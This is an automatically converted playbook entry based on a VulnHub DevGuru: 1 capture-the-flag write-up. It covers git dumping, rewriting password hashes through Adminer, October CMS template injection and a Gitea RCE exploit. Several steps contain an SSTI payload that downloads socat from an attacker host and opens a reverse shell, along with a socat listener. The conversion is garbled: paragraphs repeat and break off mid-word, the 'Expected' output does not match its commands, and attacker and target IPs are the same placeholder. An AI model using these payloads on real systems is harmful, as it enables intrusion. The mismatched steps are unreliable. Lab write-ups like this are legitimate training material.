---
id: challenge-devguru-1-3994b2
name: DevGuru: 1
description: Welcome to my another writeup! In this VulnHub DevGuru: 1 box, you'll learn: Dumping Git repository from a website, enumerating and modifying database's data in Adminer, exploiting authenticated SSTI in October CMS and authenticated RCE in Gitea version 1.12.5, bypassing sudo policy blacklist via CVE-2019-14287, privilege escalation via misconfigurated Sudo permission in sqlite3, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [devguru 1, deserialization, unknown, devguru]
tools: [nmap, gobuster, curl, wget, socat, python, strings, file, john, git]
artifacts: [.ini, .json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-2da49f662f6e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# DevGuru: 1

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-2da49f662f6e.json` (`TECH-6E84819A055D2D13`)
**Source validation:** `imported`

## When to use

- DevGuru: 1
- deserialization
- Unknown

## Steps

### 1. Service Enumeration

Host discovery: Target machine IP address: {target_ip} Attacker machine IP address: {target_ip} Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 3 ports are opened:

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|14:42:53(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|14:42:55(HKT)]
└> export LHOST=`ifconfig eth0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|14:42:15(HKT)] └> sudo netdiscover -r {target_ip}/24 [...] 4 Captured ARP Req/Rep packets, from 4 hosts. Total size: 240 _____________________________________________________________________________ IP At MAC Address Count Len MAC Vendor / Hostname ----------------------------------------------------------------------------- {target_ip} 00:50:56:c0:00:08 1 60 VMware, Inc. {target_ip} 00:50:56:ef:bb:e8 1 60 VMware, Inc. {target_ip} 00:0c:29:

### 2. HTTP on TCP port 80

Home page: In here, we can see that there's a domain called devguru.local. Found domain: devguru.local Adding that domain to /etc/hosts: In the footer, there's a copy right statement, and this web application is a HTML template made by Themefisher. We can also perform content discovery via tools like gobuster to find hidden directories and files: /backend/backend/auth: When we go there, it redirects us to /backend/backend/auth/sigin. Upon researching, the web application seems like using a CMS (

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|14:46:05(HKT)]
└> echo "$RHOSTS devguru.local" | sudo tee -a /etc/hosts
{target_ip} devguru.local
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|14:49:04(HKT)] └> gobuster dir -u http://devguru.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] /themes (Status: 301) [Size: 315] [--> http://devguru.local/themes/] /config (Status: 301) [Size: 315] [--> http://devguru.local/config/] /about (Status: 200) [Size: 18661] /services (Status: 200) [Size: 10032] /backend (Status: 302) [Size: 410] [--> http://devguru.local/backend/backend/auth] /plugins (

### 3. HTTP on TCP port 80 (command 2)

Home page: In here, we can see that there's a domain called devguru.local. Found domain: devguru.local Adding that domain to /etc/hosts: In the footer, there's a copy right statement, and this web application is a HTML template made by Themefisher. We can also perform content discovery via tools like gobuster to find hidden directories and files: /backend/backend/auth: When we go there, it redirects us to /backend/backend/auth/sigin. Upon researching, the web application seems like using a CMS (

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1/git_dumped)-[2023.08.18|15:14:17(HKT)]-[git://master ✔]
└> git log
commit 7de9115700c5656c670b34987c6fbffd39d90cf2 (HEAD -> master, origin/master)
Author: frank 
Date:   Thu Nov 19 18:42:03 2020 -0600

    first commit
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|14:49:04(HKT)] └> gobuster dir -u http://devguru.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] /themes (Status: 301) [Size: 315] [--> http://devguru.local/themes/] /config (Status: 301) [Size: 315] [--> http://devguru.local/config/] /about (Status: 200) [Size: 18661] /services (Status: 200) [Size: 10032] /backend (Status: 302) [Size: 410] [--> http://devguru.local/backend/backend/auth] /plugins (

### 4. HTTP on TCP port 80 (command 3)

Home page: In here, we can see that there's a domain called devguru.local. Found domain: devguru.local Adding that domain to /etc/hosts: In the footer, there's a copy right statement, and this web application is a HTML template made by Themefisher. We can also perform content discovery via tools like gobuster to find hidden directories and files: /backend/backend/auth: When we go there, it redirects us to /backend/backend/auth/sigin. Upon researching, the web application seems like using a CMS (

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1/git_dumped)-[2023.08.18|15:17:49(HKT)]-[git://master ✔]
└> cat storage/system.json | jq .
{
  "build": 469
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|14:49:04(HKT)] └> gobuster dir -u http://devguru.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] /themes (Status: 301) [Size: 315] [--> http://devguru.local/themes/] /config (Status: 301) [Size: 315] [--> http://devguru.local/config/] /about (Status: 200) [Size: 18661] /services (Status: 200) [Size: 10032] /backend (Status: 302) [Size: 410] [--> http://devguru.local/backend/backend/auth] /plugins (

### 5. HTTP on TCP port 8585

Home page: In here, we found TCP port 8585 is hosting the Gitea service, and its version is 1.12.5. Gitea is a lightweight DevOps platform. It brings teams and developers high-efficiency but easy operations from planning to production. (From https://about.gitea.com/) We can search for public exploits about this version of Gitea via searchsploit, an offline version of Exploit-DB: Oh! It's vulnerable to RCE (Remote Code Execution), however, it requires authentication, which means we need valid cre

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1/git_dumped)-[2023.08.18|15:44:48(HKT)]-[git://master ✔]
└> cat storage/framework/sessions/fE15ry9gija5yG3n2dnCiBEplMWBFP53zsKRRNAh
a:8:{s:6:"_token";s:40:"eZHozMsXJwcKYK5lTi4HNUBaVy0UHhLMrzaBiLD6";s:9:"_previous";a:1:{s:3:"url";s:20:"http://devguru.local";}s:6:"_flash";a:2:{s:3:"old";a:0:{}s:3:"new";a:0:{}}s:3:"url";a:0:{}s:10:"admin_auth";a:2:{i:0;i:1;i:1;s:60:"$2y$10${Redacted}";}s:6:"locale";s:2:"en";s:15:"fallback_locale";s:2:"en";s:6:"widget";a:6:{s:31:"cms-Index-TemplateList-pageList";s:100:"YToyOntzOjg6InNlbGVjdGVkIjthOjA6e31zOjE0OiJncm91cHNidXNpbmVzcyI7YToxOntzOjQ6ImJsb2ciO3M6MToiMSI7fX0=";s:34:"cms-Index-TemplateList-partialList";s:1044:"YToyOntzOjg6InNlbGVjdGVkIjthOjE5OntzOjE3OiJibG9nL2Jsb2dQb3N0Lmh0bSI7czoxOiIwIjtzOjE5OiJibG9nL2NhdGVnb3JpZXMuaHRtIjtzOjE6IjAiO3M6MTQ6ImJsb2cvcG9zdHMuaHRtIjtzOjE6IjAiO3M6MjM6ImdlbmVyaWNGb3JtL2RlZmF1bHQuaHRtIjtzOjE6IjAiO3M6MjU6ImdlbmVyaWNGb3JtL3JlY2FwdGNoYS5odG0iO3M6MToiMCI7czoxNDoiaG9tZS9hYm91dC5odG0iO3M6MToiMCI7czoyMDoiaG9tZS9jb250YWN0aG9tZS5odG0iO3M6MToiMCI7czoxNjoiaG9tZS9jb3VudGVyLmh0bSI7czoxOiIwIjtzOjEyOiJob21lL2N0YS5odG0iO3M6MToiMCI7czoxNDoiaG9tZS9pbnRyby5odG0iO3M6MToiMCI7czoxNzoiaG9tZS9zZXJ2aWNlcy5odG0iO3M6MToiMCI7czoxNToiaG9tZS9zbGlkZXIuaHRtIjtzOjE6IjAiO3M6MjA6ImhvbWUvdGVzdGltb25pYWwuaHRtIjtzOjE6IjAiO3M6MjQ6InNpdGUvYmxvZ2ludHJvaGVhZGVyLmh0bSI7czoxOiIwIjtzOjI5OiJzaXRlL2Jsb2dzaW5nbGVwb3N0aGVhZGVyLmh0bSI7czoxOiIwIjtzOjE1OiJzaXRlL2Zvb3Rlci5odG0iO3M6MToiMCI7czoxNToic2l0ZS9oZWFkZXIuaHRtIjtzOjE6IjAiO3M6MTM6InNpdGUvbWV0YS5odG0iO3M6MToiMCI7czoxNjoic2l0ZS9zY3JpcHRzLmh0bSI7czoxOiIwIjt9czoxNDoiZ3JvdXBzYnVzaW5lc3MiO2E6NDp7czo0OiJob21lIjtzOjE6IjEiO3M6NDoiYmxvZyI7czoxOiIxIjtzOjExOiJnZW5lcmljRm9ybSI7czoxOiIxIjtzOjQ6InNpdGUiO3M6MToiMSI7fX0=";s:33:"cms-Index-TemplateList-layoutList";s:36:"YToxOntzOjg6InNlbGVjdGVkIjthOjA6e319";s:34:"cms-Index-TemplateList-contentList";s:36:"YToxOntzOjg6InNlbGVjdGVkIjthOjA6e319";s:31:"backend-Users-Filter-listFilter";s:40:"YToxOntzOjEzOiJzY29wZS1yb2xlX2lkIjtOO30=";s:19:"backend-Users-Lists";s:44:"YToxOntzOjE1OiJsYXN0VmlzaXRlZFBhZ2UiO2k6MTt9";}}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|15:22:07(HKT)] └> searchsploit gitea 1.12.5 --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- Gitea 1.12.5 - Remote Code Execution (Authenticated) | multiple/webapps/49571.py --------------------------------------------------------------------- --------------------

### 6. HTTP on TCP port 8585 (command 2)

Home page: In here, we found TCP port 8585 is hosting the Gitea service, and its version is 1.12.5. Gitea is a lightweight DevOps platform. It brings teams and developers high-efficiency but easy operations from planning to production. (From https://about.gitea.com/) We can search for public exploits about this version of Gitea via searchsploit, an offline version of Exploit-DB: Oh! It's vulnerable to RCE (Remote Code Execution), however, it requires authentication, which means we need valid cre

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|15:22:07(HKT)] └> searchsploit gitea 1.12.5 --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- Gitea 1.12.5 - Remote Code Execution (Authenticated) | multiple/webapps/49571.py --------------------------------------------------------------------- --------------------

### 7. HTTP on TCP port 8585 (command 3)

Home page: In here, we found TCP port 8585 is hosting the Gitea service, and its version is 1.12.5. Gitea is a lightweight DevOps platform. It brings teams and developers high-efficiency but easy operations from planning to production. (From https://about.gitea.com/) We can search for public exploits about this version of Gitea via searchsploit, an offline version of Exploit-DB: Oh! It's vulnerable to RCE (Remote Code Execution), however, it requires authentication, which means we need valid cre

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1/git_dumped)-[2023.08.18|16:04:53(HKT)]-[git://master ✔]
└> head -n 5 adminer.php
<?php
/** Adminer - Compact database management
* @link https://www.adminer.org/
* @author Jakub Vrana, https://www.vrana.cz/
* @copyright 2007 Jakub Vrana
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|15:22:07(HKT)] └> searchsploit gitea 1.12.5 --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- Gitea 1.12.5 - Remote Code Execution (Authenticated) | multiple/webapps/49571.py --------------------------------------------------------------------- --------------------

### 8. Initial Foothold

Now, we can try to login as October CMS's database user october: It worked! Let's enumerate the database! Go to database octoberdb: Among those tables, table backend_users seems like holding all users' information. Select table backend_users: Found user frank's password hash! But, it's unable to crack: Luckily, we can just modify the password hash to login as user frank on October CMS! Generate bcrypt password hash: Modify the password hash in Adminer: Now we should be able to login as user fran

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:08:24(HKT)] └> nano frank_october_cms.hash ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:08:29(HKT)] └> john --wordlist=/usr/share/wordlists/rockyou.txt frank_october_cms.hash [...] 0g 0:00:02:19 0.13% (ETA: 2023-08-19 21:35) 0g/s 162.5p/s 162.5c/s 162.5C/s muggle..friends6 ... {{[0]|reduce('system','id')}} ... {{[0]|reduce('system','wget http://{target_ip}/socat -O /tmp/socat; chmod +x /tmp/socat; /tmp/socat TCP:{target_ip}

### 9. Initial Foothold (command 2)

Now, we can try to login as October CMS's database user october: It worked! Let's enumerate the database! Go to database octoberdb: Among those tables, table backend_users seems like holding all users' information. Select table backend_users: Found user frank's password hash! But, it's unable to crack: Luckily, we can just modify the password hash to login as user frank on October CMS! Generate bcrypt password hash: Modify the password hash in Adminer: Now we should be able to login as user fran

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:21:47(HKT)]
└> php gen_password.php
$2y$10$O5I0hiyePdikvoUwYzQtMOEK3emjotqjxWXjZCpo15b3AuC53nCuS
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:08:24(HKT)] └> nano frank_october_cms.hash ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:08:29(HKT)] └> john --wordlist=/usr/share/wordlists/rockyou.txt frank_october_cms.hash [...] 0g 0:00:02:19 0.13% (ETA: 2023-08-19 21:35) 0g/s 162.5p/s 162.5c/s 162.5C/s muggle..friends6 ... {{[0]|reduce('system','id')}} ... {{[0]|reduce('system','wget http://{target_ip}/socat -O /tmp/socat; chmod +x /tmp/socat; /tmp/socat TCP:{target_ip}

### 10. Initial Foothold (command 3)

Now, we can try to login as October CMS's database user october: It worked! Let's enumerate the database! Go to database octoberdb: Among those tables, table backend_users seems like holding all users' information. Select table backend_users: Found user frank's password hash! But, it's unable to crack: Luckily, we can just modify the password hash to login as user frank on October CMS! Generate bcrypt password hash: Modify the password hash in Adminer: Now we should be able to login as user fran

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:32:51(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:443
2023/08/18 16:32:52 socat[275576] N opening character device "/dev/pts/1" for reading and writing
2023/08/18 16:32:52 socat[275576] N listening on AF=2 0.0.0.0:443
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:08:24(HKT)] └> nano frank_october_cms.hash ┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|16:08:29(HKT)] └> john --wordlist=/usr/share/wordlists/rockyou.txt frank_october_cms.hash [...] 0g 0:00:02:19 0.13% (ETA: 2023-08-19 21:35) 0g/s 162.5p/s 162.5c/s 162.5C/s muggle..friends6 ... {{[0]|reduce('system','id')}} ... {{[0]|reduce('system','wget http://{target_ip}/socat -O /tmp/socat; chmod +x /tmp/socat; /tmp/socat TCP:{target_ip}

### 11. www-data to frank

After gaining initial foothold of a target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Find system users: System user: frank Found unusual app.ini.bak file in /var/backups/ directory: /var/backups/app.ini.bak: Oh! We found Gitea's database credentials! Let's login as gitea database user in Adminer: Among those tables, table user stands out. Select table user: We found Gitea user frank's password hash! However, I'm unable to crack it. Again, we can modif

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|17:27:59(HKT)]
└> php gen_password.php
$2y$10$y0luneMBV1AU5igeNQcUzOZwPsq3bA.zvsGJtjVO0xPsM8plSydca
```

**Expected:** www-data@devguru:/var/www/html$ awk -F':' '{ if ($3 >= 1000 && $3 <= 60000) { print $1 } }' /etc/passwd frank www-data@devguru:/var/www/html$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Nov 18 2020 . drwxr-xr-x 25 root root 4.0K Nov 19 2020 .. drwxr-x--- 7 frank frank 4.0K Nov 19 2020 frank ... www-data@devguru:/var/www/html$ ls -lah /var/backups/ total 76K drwxr-xr-x 2 root root 4.0K Aug 18 2023 . drwxr-xr-x 13 root root 4.0K Nov 19 2020 .. -rw-r--r-- 1 frank frank 56K Nov 19 2020 app.i

### 12. www-data to frank (command 2)

After gaining initial foothold of a target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Find system users: System user: frank Found unusual app.ini.bak file in /var/backups/ directory: /var/backups/app.ini.bak: Oh! We found Gitea's database credentials! Let's login as gitea database user in Adminer: Among those tables, table user stands out. Select table user: We found Gitea user frank's password hash! However, I'm unable to crack it. Again, we can modif

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/DevGuru:1)-[2023.08.18|17:29:57(HKT)]
└> searchsploit -m 49571
  Exploit: Gitea 1.12.5 - Remote Code Execution (Authenticated)
      URL: https://www.exploit-db.com/exploits/49571
     Path: /usr/share/exploitdb/exploits/multiple/webapps/49571.py
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/siunam/ctf/VulnHub/DevGuru:1/49571.py
```

**Expected:** www-data@devguru:/var/www/html$ awk -F':' '{ if ($3 >= 1000 && $3 <= 60000) { print $1 } }' /etc/passwd frank www-data@devguru:/var/www/html$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Nov 18 2020 . drwxr-xr-x 25 root root 4.0K Nov 19 2020 .. drwxr-x--- 7 frank frank 4.0K Nov 19 2020 frank ... www-data@devguru:/var/www/html$ ls -lah /var/backups/ total 76K drwxr-xr-x 2 root root 4.0K Aug 18 2023 . drwxr-xr-x 13 root root 4.0K Nov 19 2020 .. -rw-r--r-- 1 frank frank 56K Nov 19 2020 app.i

## Placeholders to review

`HKT`, `RHOSTS`, `LHOST`, `HEAD`, `LISTEN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
